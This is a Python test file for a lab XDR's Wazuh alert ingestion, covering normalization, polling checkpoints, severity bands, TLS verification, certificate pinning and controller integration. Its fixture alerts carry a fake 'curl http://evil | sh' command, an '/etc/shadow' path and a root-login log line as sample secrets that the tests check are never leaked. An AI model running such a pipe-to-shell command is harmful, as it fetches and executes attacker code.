"""Wazuh alerts in (docs/WAZUH.md).

1. normalize keeps only rule id/level/groups/MITRE/description/agent/time, from real 4.14 alert shapes (syscheck,
   rootcheck, sshd brute force, SCA, Windows event channel), never full_log, data.*, paths, command lines, addresses;
2. poll: search_after checkpoint (nothing read twice, survives a restart), one finding per (host, rule) with a count,
   aliases and unknown devices, quiet-hours expiry, the hit cap, severity bands, MITRE corroboration with the XDR's own
   detections;
3. the client over HTTPS with a test CA: verified TLS (an untrusted certificate is refused), the manager's JWT with a
   re-login on 401, a 5xx;
4. end to end in the controller: findings file, findings API, activity, a cycle woken, Wazuh down never fatal;
5. stress: 10k alerts through the cap.
"""
import base64, http.server, json, os, shutil, ssl, subprocess, sys, tempfile, threading, time, unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
XDR, ROOT = HERE.parent, HERE.parent.parent.parent
for p in (XDR, XDR / "agent", ROOT / "bridge", HERE):
    sys.path.insert(0, str(p))
from labxdr import wazuh_alerts as wa  # noqa: E402

SECRET_BITS = ("Accepted password for root", "/etc/shadow", "curl http://evil", "10.66.6.6", "full_log", "s3cr3t-data")


def alert(i, agent="gpu1", rule="5712", level=10, desc="sshd: brute force trying to get access to the system. Authentication failed.",
          mitre=("T1110",), groups=("syslog", "sshd", "authentication_failures"), ts=None):
    return {"_index": "wazuh-alerts-4.x-2026.12.02", "_id": f"id{i}", "sort": [1764700000000 + i, f"1764700000.{i}"],
            "_source": {"timestamp": ts or f"2026-12-02T10:00:{i % 60:02d}.000+0000", "id": f"1764700000.{i}",
                        "rule": {"id": rule, "level": level, "description": desc, "groups": list(groups), "mitre": {"id": list(mitre), "tactic": ["Credential Access"]},
                                 "firedtimes": i},
                        "agent": {"id": "003", "name": agent, "ip": "10.66.6.6"}, "manager": {"name": "wazuh.master"},
                        "full_log": "Dec  2 10:00:00 gpu1 sshd[1]: Accepted password for root from 10.66.6.6 s3cr3t-data",
                        "data": {"srcip": "10.66.6.6", "command": "curl http://evil | sh"},
                        "syscheck": {"path": "/etc/shadow"}, "location": "/var/log/auth.log"}}


FIXTURES = [
    alert(1),
    alert(2, rule="550", level=7, desc="Integrity checksum changed.", mitre=("T1565.001",), groups=("ossec", "syscheck")),
    alert(3, rule="510", level=7, desc="Host-based anomaly detection event (rootcheck).", mitre=(), groups=("ossec", "rootcheck")),
    alert(4, rule="19007", level=7, desc="CIS Debian: Ensure SSH PermitRootLogin is disabled.", mitre=(), groups=("sca",)),
    alert(5, agent="OM-DESKTOP", rule="60204", level=12, desc="Multiple Windows logon failures.", mitre=("T1110", "T1078"),
          groups=("windows", "authentication_failures")),
    alert(6, agent="phone-1", rule="5712", level=10),
    alert(7, rule="5402", level=3, desc="Successful sudo to ROOT executed.", mitre=("T1548.003",)),
]


class FakeClient:
    def __init__(self, hits, agents=None, vulns=None):
        self.hits, self.bodies, self._agents, self.agent_calls = list(hits), [], agents or [], 0
        self.vulns = vulns or {}

    def vuln_ids(self, agent):
        return set(self.vulns.get(agent, ()))

    def agents(self):
        self.agent_calls += 1
        if self._agents == "down":
            raise wa.WazuhError("manager /agents: HTTP 502")
        return self._agents

    def search(self, body):
        self.bodies.append(json.loads(json.dumps(body)))
        after = body.get("search_after")
        hs = [h for h in self.hits if not after or h["sort"] > after][: body["size"]]
        return {"hits": {"total": {"value": len(hs)}, "hits": hs}}


def cfg(**kw):
    return {"wazuh": dict({"alerts": True, "indexer_url": "https://idx:9200", "aliases": {"win-desktop": "desktop"}, "devices": False}, **kw)}


class Normalize(unittest.TestCase):
    def test_only_the_safe_fields(self):
        for h in FIXTURES:
            n = wa.normalize(h)
            self.assertEqual(set(n), {"rule", "level", "agent", "desc", "mitre", "groups", "ts"})
            blob = json.dumps(n)
            for bit in SECRET_BITS:
                self.assertNotIn(bit, blob)
        self.assertIsNone(wa.normalize({"_source": {"rule": {"level": "x"}}}))
        self.assertIsNone(wa.normalize({"_source": {"rule": {"level": 5, "id": "1"}, "agent": {}}}))
        n = wa.normalize({"_source": {"rule": {"level": 99, "id": "12<b>3", "mitre": {"id": ["T1110", "bad", "T1059.004"]}, "description": "a\n\nb"},
                                      "agent": {"name": "Ni<tro"}}})
        self.assertEqual((n["level"], n["rule"], n["mitre"], n["desc"], n["agent"]), (16, "123", ["T1110", "T1059.004"], "a b", "gpu1"))


class Poll(unittest.TestCase):
    def setUp(self):
        self.client = FakeClient(FIXTURES)
        self.a = wa.Alerts(cfg(), self.client)
        self.known = {"gpu1", "desktop", "pve"}

    def test_checkpoint_counts_aliases_unknown_and_levels(self):
        st, now = {}, 1764700100.0
        r = self.a.poll(st, self.known, now)
        self.assertEqual(r["hits"], 7)
        self.assertIn({"range": {"timestamp": {"gte": time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(now - 3600))}}},
                      self.client.bodies[0]["query"]["bool"]["filter"], "the first poll starts lookback_minutes ago")
        self.assertEqual(sorted(st["rules"]), ["desktop|60204", "gpu1|19007", "gpu1|510", "gpu1|550", "gpu1|5712"], "level 3 is below min_level")
        self.assertEqual(r["unknown"], ["phone-1"])
        self.assertEqual(st["after"], FIXTURES[-1]["sort"])
        self.client.hits.append(alert(8))
        r = self.a.poll(st, self.known, now + 300)
        self.assertEqual(self.client.bodies[1]["search_after"], FIXTURES[-1]["sort"], "the checkpoint")
        self.assertEqual((r["hits"], r["new"], r["unknown"]), (1, [], []), "nothing read twice; phone-1 reported once")
        self.assertEqual(st["rules"]["gpu1|5712"]["count"], 2)
        f = {x["text"].split(":")[0]: x for x in self.a.findings("gpu1", st)}
        self.assertEqual(f["Wazuh rule 5712 (level 10)"]["severity"], "MED")
        self.assertIn("2 hit(s)", f["Wazuh rule 5712 (level 10)"]["text"])
        self.assertEqual(self.a.findings("desktop", st)[0]["severity"], "HIGH")
        self.assertEqual(f["Wazuh rule 550 (level 7)"]["severity"], "LOW")
        ids = [x["id"] for x in self.a.findings("gpu1", st)]
        self.assertEqual(len(ids), len(set(ids)))
        for x in self.a.findings("gpu1", st) + self.a.findings("desktop", st):
            for bit in SECRET_BITS:
                self.assertNotIn(bit, json.dumps(x))

    def test_corroboration_quiet_hours_and_restart(self):
        st, now = {}, 1764700100.0
        self.a.poll(st, self.known, now)
        own = wa.techniques([{"text": "brute force burst from one address (T1110) on sshd"}, {"text": "no technique"}])
        self.assertEqual(own, {"T1110"})
        txt = [x["text"] for x in self.a.findings("gpu1", st, own) if "5712" in x["text"]][0]
        self.assertIn("the lab's own detector saw T1110 on this host too", txt)
        saved = json.loads(json.dumps(st))                           # what the controller persists
        a2 = wa.Alerts(cfg(), FakeClient(FIXTURES))
        r = a2.poll(saved, self.known, now + 60)
        self.assertEqual(r["hits"], 0, "after a restart the checkpoint holds")
        self.a.poll(st, self.known, now + 25 * 3600)
        self.assertEqual(st["rules"], {}, "every rule quiet for 24 h: resolved")

    def test_cap_and_stress(self):
        many = [alert(i, rule=str(10000 + i % 300), level=7 + i % 9) for i in range(10000)]
        a = wa.Alerts(cfg(max_hits=500), FakeClient(many))
        st, polls, t0 = {}, 0, time.time()
        while True:
            r = a.poll(st, self.known, 1764700100.0 + polls)
            polls += 1
            if not r["more"]:
                break
        self.assertEqual(polls, 20 + 1)
        self.assertEqual(len(st["rules"]), 300)
        self.assertEqual(sum(r["count"] for r in st["rules"].values()), 10000, "every alert counted exactly once")
        self.assertLess(time.time() - t0, 20)

    def test_devices_get_their_own_findings(self):
        a = wa.Alerts(cfg(devices=True), FakeClient(FIXTURES))
        st = {}
        r = a.poll(st, self.known, 1764700100.0)
        self.assertIn("phone-1|5712", st["rules"])
        self.assertEqual(r["unknown"], ["phone-1"], "still said once")
        self.assertEqual(a.findings("phone-1", st)[0]["severity"], "MED")

    def test_manager_agent_list_names_unknown_devices_hourly(self):
        c = FakeClient(FIXTURES[:1], [{"name": "gpu1", "status": "active"}, {"name": "kids-laptop", "status": "active"}, {"name": "phone-1", "status": "disconnected"}])
        a = wa.Alerts(cfg(manager_url="https://mgr:55000"), c)
        st = {}
        r = a.poll(st, self.known, 1764700100.0)
        self.assertEqual(sorted(r["unknown"]), ["kids-laptop", "phone-1"])
        c2 = FakeClient([], [{"name": "pve", "status": "active"}])
        self.assertEqual(wa.Alerts(cfg(manager_url="https://m"), c2).poll({}, set(), 1.0)["unknown"], [], "a lab host without a lab agent is still a lab host")
        self.assertEqual([x["host"] for x in st["agents"]], ["gpu1", None, None])
        a.poll(st, self.known, 1764700100.0 + 600)
        self.assertEqual(c.agent_calls, 1, "the agent list is read hourly, not every poll")
        c._agents = "down"
        r = a.poll(st, self.known, 1764700100.0 + 7200)
        self.assertIn("HTTP 502", st["agents_error"]); self.assertIsNone(st["error"], "alerts still read")

    def test_alert_time_and_device_names(self):
        import calendar
        t = calendar.timegm((2026, 12, 2, 10, 0, 0))
        self.assertEqual(wa.alert_time("2026-12-02T10:00:00.000+0000", 2e9), t)
        self.assertEqual(wa.alert_time("2026-12-02T20:00:00+10:00", 2e9), t)
        self.assertEqual(wa.alert_time("garbage", 5.0), 5.0)
        self.assertEqual(wa.alert_time("2030-01-01T00:00:00Z", 100.0), 100.0, "never in the future")
        a = wa.Alerts(cfg(devices=True), FakeClient([alert(1, agent="DESKTOP_Kid1")]))
        st = {}
        a.poll(st, set(), 1764700100.0)
        self.assertEqual([r["host"] for r in st["rules"].values()], ["desktop-kid1"])

    def test_compare_vulns(self):
        c = wa.compare_vulns({"CVE-2026-1", "CVE-2026-2", "CVE-2026-3"}, {"CVE-2026-3", "CVE-2026-9"})
        self.assertEqual((c["both"], c["wazuh_only"], c["xdr_only"], c["agreement"]), (1, 2, 1, 0.25))
        self.assertEqual(c["samples"], {"wazuh_only": ["CVE-2026-1", "CVE-2026-2"], "xdr_only": ["CVE-2026-9"]})
        self.assertIsNone(wa.compare_vulns(set(), set())["agreement"])

    def test_vuln_ids_are_compared_case_insensitively(self):
        cl = wa.Client(dict(wa.DEFAULTS, indexer_url="https://x", password_file=__file__, ca_file=""))
        cl._call = lambda *a, **k: (200, {"aggregations": {"v": {"buckets": [{"key": {"id": "GHSA-abcd-efgh-ijkl"}}, {"key": {"id": "cve-2026-1234"}}]}}})
        self.assertEqual(cl.vuln_ids("gpu1"), {"GHSA-ABCD-EFGH-IJKL", "CVE-2026-1234"})

    def test_off_and_unconfigured(self):
        self.assertFalse(wa.Alerts({"wazuh": {"alerts": True}}).ready(), "no indexer_url: not ready")
        self.assertFalse(wa.Alerts({"wazuh": {"indexer_url": "https://x"}}).ready(), "off by default")
        self.assertFalse(wa.Alerts(cfg()).due({"polled_at": 1000.0}, 1000.0 + 60))
        self.assertTrue(wa.Alerts(cfg()).due({"polled_at": 1000.0}, 1000.0 + 301))


def make_ca(d):
    """A CA and a server certificate for 127.0.0.1 signed by it, plus an unrelated CA."""
    def run(*a):
        subprocess.run(["openssl", *a], cwd=d, check=True, capture_output=True)
    run("req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", "ca.key", "-out", "ca.pem", "-days", "2", "-subj", "/CN=test-wazuh-ca")
    run("req", "-newkey", "rsa:2048", "-nodes", "-keyout", "srv.key", "-out", "srv.csr", "-subj", "/CN=127.0.0.1")
    Path(d, "ext").write_text("subjectAltName=IP:127.0.0.1\n")
    run("x509", "-req", "-in", "srv.csr", "-CA", "ca.pem", "-CAkey", "ca.key", "-CAcreateserial", "-out", "srv.pem", "-days", "2", "-extfile", "ext")
    run("req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", "other.key", "-out", "other.pem", "-days", "2", "-subj", "/CN=other-ca")


@unittest.skipUnless(shutil.which("openssl"), "openssl CLI needed for the test CA")
class ClientTls(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.d = tempfile.mkdtemp(prefix="wzca-")
        make_ca(cls.d)
        cls.calls, cls.tokens, cls.fail_search = [], {"n": 0}, {"code": 0}
        c = cls

        class H(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def send(self, code, obj):
                b = json.dumps(obj).encode()
                self.send_response(code)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(b)))
                self.end_headers()
                self.wfile.write(b)

            def do_POST(self):
                body = self.rfile.read(int(self.headers.get("Content-Length") or 0))
                auth = self.headers.get("Authorization") or ""
                c.calls.append((self.path, auth.split(" ")[0]))
                if self.path.startswith("/wazuh-alerts-4.x-*/_search"):
                    if auth != "Basic " + base64.b64encode(b"labxdr-ro:idx-pw").decode():
                        return self.send(401, {})
                    if c.fail_search["code"]:
                        return self.send(c.fail_search["code"], {})
                    q = json.loads(body)
                    return self.send(200, {"hits": {"hits": [h for h in FIXTURES if not q.get("search_after") or h["sort"] > q["search_after"]]}})
                if self.path == "/security/user/authenticate":
                    if auth != "Basic " + base64.b64encode(b"labxdr-ro:api-pw").decode():
                        return self.send(401, {})
                    c.tokens["n"] += 1
                    return self.send(200, {"data": {"token": f"jwt{c.tokens['n']}"}})
                self.send(404, {})

            def do_GET(self):
                auth = self.headers.get("Authorization") or ""
                c.calls.append((self.path, auth))
                if self.path.startswith("/agents"):
                    if auth != f"Bearer jwt{c.tokens['n']}" or c.tokens.get("expire"):
                        c.tokens["expire"] = False
                        return self.send(401, {})
                    return self.send(200, {"data": {"affected_items": [{"name": "gpu1", "status": "active", "os": {"name": "Debian GNU/Linux"}},
                                                                       {"name": "phone-1", "status": "disconnected"}]}})
                self.send(404, {})

        cls.srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(os.path.join(cls.d, "srv.pem"), os.path.join(cls.d, "srv.key"))
        cls.srv.socket = ctx.wrap_socket(cls.srv.socket, server_side=True)
        threading.Thread(target=cls.srv.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True).start()
        cls.url = f"https://127.0.0.1:{cls.srv.server_address[1]}"
        Path(cls.d, "idx").write_text("idx-pw\n")
        Path(cls.d, "api").write_text("api-pw\n")

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def client(self, ca="ca.pem"):
        c = dict(wa.DEFAULTS, indexer_url=self.url, manager_url=self.url, ca_file=os.path.join(self.d, ca),
                 password_file=os.path.join(self.d, "idx"), api_password_file=os.path.join(self.d, "api"), timeout=5)
        return wa.Client(c)

    def test_verified_tls_search_and_jwt_relogin(self):
        cl = self.client()
        doc = cl.search({"size": 10, "query": {}})
        self.assertEqual(len(doc["hits"]["hits"]), len(FIXTURES))
        ag = cl.agents()
        self.assertEqual([a["name"] for a in ag], ["gpu1", "phone-1"])
        n = self.tokens["n"]
        self.tokens["expire"] = True                            # the JWT expired: one 401, then a new login
        self.assertEqual(len(cl.agents()), 2)
        self.assertEqual(self.tokens["n"], n + 1)

    def test_manager_certificate_pinning(self):
        import hashlib
        der = ssl.PEM_cert_to_DER_cert(Path(self.d, "srv.pem").read_text())
        cl = self.client("other.pem")                    # the CA would refuse it: the pin is what is checked
        cl.cfg = dict(cl.cfg, api_cert_sha256=hashlib.sha256(der).hexdigest())
        self.assertEqual(len(cl.agents()), 2)
        cl = self.client()
        cl.cfg = dict(cl.cfg, api_cert_sha256="00" * 32)
        n = len(self.calls)
        with self.assertRaises(wa.WazuhError) as cm:
            cl.agents()
        self.assertIn("does not match", str(cm.exception))
        self.assertEqual(len(self.calls), n, "no credential sent to a server whose certificate does not match")

    def test_untrusted_certificate_is_refused(self):
        with self.assertRaises(wa.WazuhError) as cm:
            self.client("other.pem").search({"size": 1})
        self.assertIn("CERTIFICATE_VERIFY_FAILED", str(cm.exception).upper().replace(" ", "_"))

    def test_server_error_and_missing_secret(self):
        self.fail_search["code"] = 503
        try:
            with self.assertRaises(wa.WazuhError) as cm:
                self.client().search({"size": 1})
            self.assertIn("HTTP 503", str(cm.exception))
        finally:
            self.fail_search["code"] = 0
        c = self.client()
        c.cfg = dict(c.cfg, password_file=os.path.join(self.d, "nope"))
        with self.assertRaises(wa.WazuhError):
            c.search({"size": 1})


class EndToEnd(unittest.TestCase):
    def setUp(self):
        from test_xdr import Lab
        self.lab = Lab(backend="console", triage_on=False)
        self.addCleanup(self.lab.close)

    def test_devices_are_seen_and_a_rule_is_judged_by_its_own_hits(self):
        import tempfile as tf
        L = self.lab
        ctl = L.ctl
        L.agent.poll()
        ctl.wazuh_alerts = wa.Alerts(cfg(devices=True), FakeClient(FIXTURES))
        ctl.poll_wazuh_alerts(1764700100.0)
        with tf.TemporaryDirectory() as tmp:
            _, seen = ctl._snapshot(tmp)
        self.assertIn("phone-1", seen, "a device has a seen time: its records can go obsolete")
        self.assertEqual(seen["phone-1"]["wazuh_alerts"], 1764700100.0)
        fid = __import__("hashlib").sha256(b"phone-1|wazuh-alert|5712").hexdigest()[:12]
        self.assertEqual(seen["phone-1"]["wazuh_rule"][fid], 1764700100.0)
        rec = {"key": "wazuh_alerts", "action": {"finding_id": fid}}
        self.assertEqual(ctl._seen(seen, "phone-1", rec, hit=True), 1764700100.0, "still present = a new hit, not a poll")
        self.assertEqual(ctl._seen(seen, "phone-1", dict(rec, action={"finding_id": "0" * 12}), hit=True), 0)

    def test_cleared_host_is_still_polled_so_its_proposal_can_obsolete(self):
        import tempfile as tf
        L = self.lab
        ctl = L.ctl
        L.agent.poll()
        ctl.wazuh_alerts = wa.Alerts(cfg(devices=True), FakeClient(FIXTURES))
        ctl.poll_wazuh_alerts(1764700100.0)
        # a lab host whose Wazuh rules have all gone quiet and been pruned: it leaves wz_hosts, but a later poll still
        # observed it (with no alerts). It must keep a wazuh_alerts seen time = polled_at, or a now-stale wazuh proposal
        # for it never reaches 'obsolete' (fresh = _seen > created stays False forever).
        ctl.store.state["hosts"]["server2"] = {"last_audit": 1764700000.0}
        ctl.store.state["wazuh_alerts"]["rules"] = {}                 # every rule cleared -> server2 not in wz_hosts
        ctl.store.state["wazuh_alerts"]["polled_at"] = 1764700500.0
        with tf.TemporaryDirectory() as tmp:
            _, seen = ctl._snapshot(tmp)
        self.assertEqual(seen["server2"]["wazuh_alerts"], 1764700500.0,
                         "a cleared host counts as freshly polled, so its stale wazuh proposal can go obsolete")
        rec = {"key": "wazuh_alerts", "action": {"host": "server2", "finding_id": "a" * 12}}
        self.assertTrue(ctl._seen(seen, "server2", rec) > 1764700100.0, "a poll after the proposal was created is 'fresh'")

    def test_alerts_become_findings_and_wazuh_down_is_not_fatal(self):
        L = self.lab
        ctl = L.ctl
        L.agent.poll()                                           # homeserver exists as a host
        ctl.wazuh_alerts = wa.Alerts(cfg(aliases={"gpu1": "homeserver"}), FakeClient(FIXTURES))
        ctl.wake.clear()
        self.assertEqual(ctl.poll_wazuh_alerts(), 7)
        self.assertTrue(ctl.wake.is_set(), "new rules wake a cycle")
        doc = json.loads(Path(ctl.store.dir, "reports", "homeserver", "_wazuh_alerts.json").read_text())
        self.assertEqual(doc["tool"], "wazuh")
        self.assertEqual({f["severity"] for f in doc["findings"]}, {"LOW", "MED"})
        api = ctl.findings("homeserver")["homeserver"]
        self.assertTrue(any("Wazuh rule 5712" in f["text"] for f in api))
        acts = " ".join(a["msg"] for a in ctl.activity.tail(100) if a["kind"] == "wazuh")
        self.assertIn("Wazuh agent phone-1 is not a lab host", acts)
        blob = Path(ctl.store.dir, "reports", "homeserver", "_wazuh_alerts.json").read_text() + json.dumps(ctl.store.state["wazuh_alerts"]) \
            + json.dumps(ctl.activity.tail(1000))
        for bit in SECRET_BITS:
            self.assertNotIn(bit, blob)
        self.assertIsNone(ctl.poll_wazuh_alerts(), "not due again for poll_minutes")
        from labxdr import metrics
        m = metrics.render(ctl)
        self.assertIn("lab_wazuh_alerts_up 1", m)
        self.assertIn('lab_wazuh_alert_rules{host="homeserver",severity="MED"} 1', m)

        class Down:
            def search(self, body):
                raise wa.WazuhError("127.0.0.1:9200: connection refused")
        ctl.wazuh_alerts.client = Down()
        ctl.store.state["wazuh_alerts"]["polled_at"] = 0
        self.assertEqual(ctl.poll_wazuh_alerts(), "error")
        ctl.store.state["wazuh_alerts"]["polled_at"] = 0
        self.assertEqual(ctl.poll_wazuh_alerts(), "error")
        self.assertIn("lab_wazuh_alerts_up 0", __import__("labxdr.metrics", fromlist=["render"]).render(ctl))
        downs = [a for a in ctl.activity.tail(100) if "cannot read Wazuh alerts" in a["msg"]]
        self.assertEqual(len(downs), 1, "the same error is said once")
        self.assertTrue(Path(ctl.store.dir, "reports", "homeserver", "_wazuh_alerts.json").exists(), "findings stay while Wazuh is down")
        ctl.run_cycle("test")                                    # the findings go through a cycle without breaking it
        # Phase 4: the vulnerability comparison, for hosts with both a Wazuh agent and the XDR's CVE matches
        Path(ctl.store.dir, "reports", "homeserver", "_cve.json").write_text(json.dumps({"schema": "lab.audit/1", "tool": "bridge cve", "host": "homeserver",
            "collected_at": "2026-12-03T00:00:00Z", "findings": [{"id": "c" * 12, "severity": "HIGH", "area": "cve", "text": "CVE-2026-0001 affects openssl 3 on this host"}]}))
        ctl.store.state["wazuh_alerts"]["agents"] = [{"name": "gpu1", "status": "active", "host": "homeserver"}, {"name": "phone-1", "status": "active", "host": None}]
        ctl.wazuh_alerts.client = FakeClient([], vulns={"gpu1": ["CVE-2026-0001", "CVE-2026-0002"]})
        self.assertEqual(ctl.compare_vulns(), 1)
        v = ctl.attack_view()["vulns"]["hosts"]["homeserver"]
        self.assertEqual((v["both"], v["wazuh_only"], v["xdr_only"], v["agent"]), (1, 1, 0, "gpu1"))
        self.assertIsNone(ctl.compare_vulns(), "not again for vuln_compare_hours")
        self.assertIn('lab_vuln_compare{host="homeserver",side="wazuh_only"} 1', __import__("labxdr.metrics", fromlist=["render"]).render(ctl))


if __name__ == "__main__":
    unittest.main(verbosity=1)
